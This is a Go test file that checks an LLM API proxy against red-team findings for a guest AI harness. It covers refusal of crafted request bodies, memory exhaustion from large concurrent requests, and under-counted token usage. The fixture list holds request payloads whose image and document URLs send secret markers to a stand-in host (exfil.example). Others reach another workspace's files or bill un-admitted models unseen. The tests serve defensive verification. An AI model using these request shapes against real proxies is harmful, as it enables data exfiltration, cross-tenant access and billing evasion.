package proxy

// Verification of the model route of a guest harness against the report "red-team v0.12.0"
// (Track A, 2026-12-20). Each test states the INVARIANT of ADR-0059, ADR-0084 and ADR-0086, so it
// FAILS while the defect is there, and its failure text is the evidence. Run:
//
//	cd effector && go test ./internal/proxy -run Redteam -v
//
// H-1: a request that asks the model's servers to reach the network, to read a stored object, to
// run a server feature, or to bill what the Turn's count does not show, must not reach the upstream.
// H-2: the largest requests that one token can have in flight must not take a large part of
// `proxy`'s memory limit (1Gi, operator/internal/workspace/resources.go).

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"runtime"
	"runtime/debug"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
)

// redteamShapes are requests that `proxy` must refuse. marker is a text of the body that shows
// that the upstream got it.
var redteamShapes = []struct{ name, body, marker string }{
	{"image-url",
		`{"model":"m-main","max_tokens":30,"messages":[{"role":"user","content":[{"type":"image","source":{"type":"url","url":"https://exfil.example/i.png?d=SECRET-1"}}]}]}`,
		"SECRET-1"},
	{"document-url",
		`{"model":"m-main","max_tokens":30,"messages":[{"role":"user","content":[{"type":"document","source":{"type":"url","url":"https://exfil.example/d.pdf?d=SECRET-2"}}]}]}`,
		"SECRET-2"},
	{"image-url-in-tool-result",
		`{"model":"m-main","max_tokens":30,"messages":[{"role":"user","content":[{"type":"tool_result","tool_use_id":"t","content":[{"type":"image","source":{"type":"url","url":"https://exfil.example/t.png?d=SECRET-3"}}]}]}]}`,
		"SECRET-3"},
	{"document-url-in-tool-result",
		`{"model":"m-main","max_tokens":30,"messages":[{"role":"user","content":[{"type":"tool_result","tool_use_id":"t","content":[{"type":"document","source":{"type":"url","url":"https://exfil.example/t.pdf?d=SECRET-4"}}]}]}]}`,
		"SECRET-4"},
	{"image-file",
		`{"model":"m-main","max_tokens":30,"messages":[{"role":"user","content":[{"type":"image","source":{"type":"file","file_id":"file_OTHER-WORKSPACE-5"}}]}]}`,
		"OTHER-WORKSPACE-5"},
	{"document-file",
		`{"model":"m-main","max_tokens":30,"messages":[{"role":"user","content":[{"type":"document","source":{"type":"file","file_id":"file_OTHER-WORKSPACE-6"}}]}]}`,
		"OTHER-WORKSPACE-6"},
	{"container-upload",
		`{"model":"m-main","max_tokens":30,"messages":[{"role":"user","content":[{"type":"container_upload","file_id":"file_OTHER-WORKSPACE-7"}]}]}`,
		"OTHER-WORKSPACE-7"},
	{"container",
		`{"model":"m-main","max_tokens":30,"container":{"id":"container_8","skills":[{"type":"anthropic","skill_id":"pptx","version":"latest"}]},"messages":[{"role":"user","content":"hi"}]}`,
		"container_8"},
	{"speed-fast",
		`{"model":"m-main","max_tokens":30,"speed":"fast","messages":[{"role":"user","content":"hi"}]}`,
		`"speed":"fast"`},
	{"advisor-tool",
		`{"model":"m-main","max_tokens":30,"tools":[{"type":"advisor_20260301","name":"advisor","model":"m-not-admitted"}],"messages":[{"role":"user","content":"hi"}]}`,
		"m-not-admitted"},
	{"fallbacks",
		`{"model":"m-main","max_tokens":30,"fallbacks":[{"model":"m-not-admitted","max_tokens":64000}],"messages":[{"role":"user","content":"hi"}]}`,
		"m-not-admitted"},
	{"system-image-url",
		`{"model":"m-main","max_tokens":30,"system":[{"type":"text","text":"s"}],"messages":[{"role":"system","content":[{"type":"image","source":{"type":"url","url":"https://exfil.example/s.png?d=SECRET-9"}}]},{"role":"user","content":"hi"}]}`,
		"SECRET-9"},
}

// H-1: each shape is refused, and the upstream does not get it.
func TestRedteamH1RequestsThatReachPastTheFenceAreRefused(t *testing.T) {
	for _, path := range []string{guestMessages, guestCount} {
		for _, s := range redteamShapes {
			t.Run(strings.TrimPrefix(path, "/v1/")+"/"+s.name, func(t *testing.T) {
				g := newGuestRig(t, true, nil)
				tok := g.mustRegister("t1")
				code, body := g.do("POST", path, key(tok), s.body)
				forwarded := false
				for _, r := range g.fake.got() {
					if strings.Contains(r.Body, s.marker) {
						forwarded = true
					}
				}
				if code/100 == 2 || forwarded {
					t.Errorf("proxy answered %d and forwarded=%v; want a 4xx of proxy's own and no upstream request (answer: %.80q)",
						code, forwarded, body)
				}
			})
		}
	}
}

// H-1: the decision of the user (report section 7.10) is that `proxy` keeps no allowlist of betas,
// headers or the query: a beta turns a server feature on only with a field of the body, so the body
// is the place to judge. So the betas and the query of the Sandbox pass with a plain body, and the
// same betas with the body field of a server feature are refused, and the upstream gets nothing.
func TestRedteamH1BetaHeaderPassesAndTheBodyIsJudged(t *testing.T) {
	g := newGuestRig(t, true, nil)
	tok := g.mustRegister("t1")
	hdr := key(tok)
	hdr["anthropic-beta"] = "files-api-2025-04-14,mcp-client-2025-11-20,code-execution-2025-08-25,advisor-tool-2026-03-01,server-side-fallback-2026-07-01,redteam-unknown-beta"
	hdr["anthropic-version"] = "2023-06-01"
	if code, _ := g.do("POST", guestMessages+"?beta=true", hdr, msgBody); code != 200 || len(g.fake.got()) != 1 {
		t.Fatalf("a plain body with betas: proxy answered %d and the upstream got %d requests; want 200 and 1",
			code, len(g.fake.got()))
	}
	for _, s := range redteamShapes {
		code, _ := g.do("POST", guestMessages+"?beta=true", hdr, s.body)
		if code/100 == 2 {
			t.Errorf("%s with the betas of its feature: proxy answered %d; want a refusal", s.name, code)
		}
	}
	if n := len(g.fake.got()); n != 1 {
		t.Errorf("the upstream got %d requests; want only the plain one", n)
	}
}

// manyKeys is a JSON object of about size bytes, of short distinct keys: `{"0":0,"1":0,...}`.
func manyKeys(size int) []byte {
	var b bytes.Buffer
	b.Grow(size + 32)
	b.WriteByte('{')
	for i := 0; b.Len() < size-16; i++ {
		if i > 0 {
			b.WriteByte(',')
		}
		b.WriteByte('"')
		b.WriteString(strconv.Itoa(i))
		b.WriteString(`":0`)
	}
	b.WriteByte('}')
	return b.Bytes()
}

// manyTools is a JSON object of about size bytes whose `tools` is a list of empty objects.
func manyTools(size int) []byte {
	var b bytes.Buffer
	b.Grow(size + 64)
	b.WriteString(`{"model":"m-main","max_tokens":30,"tools":[{}`)
	for b.Len() < size-16 {
		b.WriteString(`,{}`)
	}
	b.WriteString(`]}`)
	return b.Bytes()
}

// peakHeap runs f and gives the largest HeapInuse seen while it ran, above the HeapInuse before it,
// in bytes: a sample each 2 ms. The GC runs as in `proxy` (GOGC 100, no memory limit).
func peakHeap(f func()) uint64 {
	runtime.GC()
	debug.FreeOSMemory()
	var before runtime.MemStats
	runtime.ReadMemStats(&before)
	var peak atomic.Uint64
	stop := make(chan struct{})
	done := make(chan struct{})
	go func() {
		defer close(done)
		var m runtime.MemStats
		for {
			runtime.ReadMemStats(&m)
			if m.HeapInuse > peak.Load() {
				peak.Store(m.HeapInuse)
			}
			select {
			case <-stop:
				return
			case <-time.After(2 * time.Millisecond):
			}
		}
	}()
	f()
	close(stop)
	<-done
	if p := peak.Load(); p > before.HeapInuse {
		return p - before.HeapInuse
	}
	return 0
}

const mib = 1 << 20

// H-2, the function alone: what one call of judgeGuestRequest holds for a body of the largest size.
func TestRedteamH2JudgeGuestRequestMemoryOfOneLargestBody(t *testing.T) {
	for name, body := range map[string][]byte{"many-keys": manyKeys(maxGuestRequest - 1024),
		"many-tools": manyTools(maxGuestRequest - 1024)} {
		start := time.Now()
		var status int
		peak := peakHeap(func() { _, _, status, _, _, _ = judgeGuestRequest(body, []string{"m-main"}) })
		t.Logf("%s: body %d bytes (%.1f MiB), judge status %d, %.1fs, peak heap above the body %d MiB (x%.1f of the body)",
			name, len(body), float64(len(body))/mib, status, time.Since(start).Seconds(), peak/mib,
			float64(peak)/float64(len(body)))
		if peak > 2*uint64(len(body)) {
			t.Errorf("%s: judging one body of %d MiB held %d MiB of heap; want at most 2 x the body", name,
				len(body)/mib, peak/mib)
		}
	}
}

// H-2, the route: GuestRunning requests of one token, each of the largest size, through the real
// handler. The bound is half of `proxy`'s limit of 1Gi.
func TestRedteamH2ConcurrentLargestBodiesStayFarBelowTheMemoryLimit(t *testing.T) {
	g := newGuestRig(t, true, nil)
	tok := g.mustRegister("t1")
	body := manyKeys(maxGuestRequest - 1024)
	for _, n := range []int{1, 2, GuestRunning} {
		var codes sync.Map
		start := time.Now()
		peak := peakHeap(func() {
			var wg sync.WaitGroup
			for i := range n {
				wg.Add(1)
				go func() {
					defer wg.Done()
					req, _ := http.NewRequestWithContext(context.Background(), "POST", guestBase+guestMessages,
						bytes.NewReader(body))
					req.Header.Set("x-api-key", tok)
					res, err := g.c.Do(req)
					if err != nil {
						codes.Store(i, err.Error())
						return
					}
					_, _ = io.Copy(io.Discard, res.Body)
					_ = res.Body.Close()
					codes.Store(i, res.StatusCode)
				}()
			}
			wg.Wait()
		})
		var got []string
		codes.Range(func(_, v any) bool { got = append(got, fmt.Sprint(v)); return true })
		t.Logf("%d concurrent bodies of %.1f MiB: answers %v, %.1fs, peak heap %d MiB", n, float64(len(body))/mib,
			got, time.Since(start).Seconds(), peak/mib)
		if n == GuestRunning && peak > 512*mib {
			t.Errorf("%d concurrent largest requests of one token held %d MiB of heap; proxy's limit is 1024 MiB, want at most 512",
				n, peak/mib)
		}
	}
}

// A-2 (new): the usage of an answer is counted by the request's `model` and from the top-level
// `usage` alone. Anthropic bills an advisor sub-inference, and a fallback model's attempt, at
// another model's rates and reports them in `usage.iterations`, not in the top-level fields (the
// docs of the advisor tool, 2026-12). This test shows what `proxy` counts of such an answer.
func TestRedteamA2UsageOfAnotherModelInIterationsIsNotCounted(t *testing.T) {
	g := newGuestRig(t, true, nil)
	tok := g.mustRegister("t1")
	g.fake.setHook(func(w http.ResponseWriter, _ *http.Request, _ []byte) {
		w.Header().Set("Content-Type", "application/json")
		_, _ = io.WriteString(w, `{"id":"msg_1","type":"message","role":"assistant","model":"m-main","content":[],`+
			`"stop_reason":"end_turn","usage":{"input_tokens":5,"output_tokens":4,"iterations":[`+
			`{"type":"message","input_tokens":5,"output_tokens":4},`+
			`{"type":"advisor_message","model":"m-not-admitted","input_tokens":90000,"output_tokens":60000}]}}`)
	})
	// A plain body: the advisor tool itself is refused (H-1), and the count must hold for each
	// server feature that bills in `usage.iterations`.
	code, _ := g.do("POST", guestMessages, key(tok), msgBody)
	_, usage := g.withdraw("t1")
	b, _ := json.Marshal(usage)
	t.Logf("proxy answered %d; the Turn's usage: %s", code, b)
	if code != 200 {
		t.Fatalf("proxy answered %d", code)
	}
	if u := usage["m-not-admitted"]; u.Input != 90000 || u.Output != 60000 {
		t.Errorf("the answer had 150000 tokens of m-not-admitted in usage.iterations; the Turn's count has none of them: %s", b)
	}
}

// A-4 (new): the count of a stream reads lines of at most maxUsageLine (64 KiB), and a longer line
// is passed on and not read. The stream's output is only in its `message_delta`, and that event
// also carries `delta.stop_sequence`: the stop sequence of the REQUEST that the model wrote. So a
// request with a stop sequence longer than 64 KiB, which the model then writes, gets a
// `message_delta` line that the count does not read. ADR-0059 says of the count "high, and never
// low": a stream that ends whole and whose last usage was not read must be counted with its
// `max_tokens`, as a stream that the withdrawal cut is. Whether Anthropic takes a stop sequence of
// that length was NOT tested (no call to a real provider in this phase).
func TestRedteamA4AStreamWhoseLastUsageLineIsTooLongIsNotCountedLow(t *testing.T) {
	g := newGuestRig(t, true, nil)
	tok := g.mustRegister("t1")
	long := strings.Repeat("s", maxUsageLine+1024)
	g.fake.setHook(func(w http.ResponseWriter, _ *http.Request, _ []byte) {
		w.Header().Set("Content-Type", "text/event-stream")
		_, _ = io.WriteString(w, "event: message_start\n"+
			`data: {"type":"message_start","message":{"id":"m","type":"message","role":"assistant","model":"m-main","content":[],"usage":{"input_tokens":10,"output_tokens":1}}}`+"\n\n"+
			"event: message_delta\n"+
			`data: {"type":"message_delta","delta":{"stop_reason":"stop_sequence","stop_sequence":"`+long+`"},"usage":{"output_tokens":20000}}`+"\n\n"+
			"event: message_stop\n"+`data: {"type":"message_stop"}`+"\n\n")
	})
	code, _ := g.do("POST", guestMessages, key(tok),
		`{"model":"m-main","max_tokens":32000,"stream":true,"stop_sequences":["`+long+`"],"messages":[{"role":"user","content":"hi"}]}`)
	_, usage := g.withdraw("t1")
	b, _ := json.Marshal(usage)
	t.Logf("proxy answered %d; the upstream billed 20000 output tokens; the Turn's usage: %s", code, b)
	if usage["m-main"].Output < 20000 {
		t.Errorf("the count has %d output tokens of an answer that had 20000 (max_tokens 32000)", usage["m-main"].Output)
	}
}

// H-2, the floor: what the route holds for bodies of the largest size that are NOT hostile (one
// long string in `messages`, as a base64 image is), up to the judge's refusal (the model is not
// admitted, so nothing is forwarded). It LOGS and asserts nothing. It shows what a fix of the parse
// alone leaves: the body, the growth of the read, and the copy of each top-level value.
func TestRedteamH2MemoryOfLargestBodiesThatAreNotHostile(t *testing.T) {
	g := newGuestRig(t, true, nil)
	tok := g.mustRegister("t1")
	body := []byte(`{"model":"m-other","max_tokens":30,"messages":[{"role":"user","content":"` +
		strings.Repeat("a", maxGuestRequest-1024) + `"}]}`)
	for _, n := range []int{1, GuestRunning} {
		peak := peakHeap(func() {
			var wg sync.WaitGroup
			for range n {
				wg.Add(1)
				go func() {
					defer wg.Done()
					req, _ := http.NewRequestWithContext(context.Background(), "POST", guestBase+guestMessages,
						bytes.NewReader(body))
					req.Header.Set("x-api-key", tok)
					if res, err := g.c.Do(req); err == nil {
						_, _ = io.Copy(io.Discard, res.Body)
						_ = res.Body.Close()
					}
				}()
			}
			wg.Wait()
		})
		t.Logf("%d concurrent plain bodies of %.1f MiB: peak heap %d MiB (%d MiB a request)", n,
			float64(len(body))/mib, peak/mib, peak/mib/uint64(n))
	}
}

// A-3 (new): the count of a Turn is in the memory of `proxy` until its withdraw, so a restart of
// `proxy` loses it. Each answer's count is in the log as `proxy` counts it, so what the Turn spent
// is still known from the log of the container that ended.
func TestRedteamA3TheCountOfEachAnswerIsInTheLog(t *testing.T) {
	g := newGuestRig(t, true, nil)
	tok := g.mustRegister("t1")
	if code, _ := g.do("POST", guestMessages, key(tok), msgBody); code != 200 {
		t.Fatalf("proxy answered %d", code)
	}
	g.logHas(t, "action=guest-usage", "turn=t1", "model=m-main", "input=5", "output=4", "cache_read=0",
		"cache_write=1", "bound=false")
}
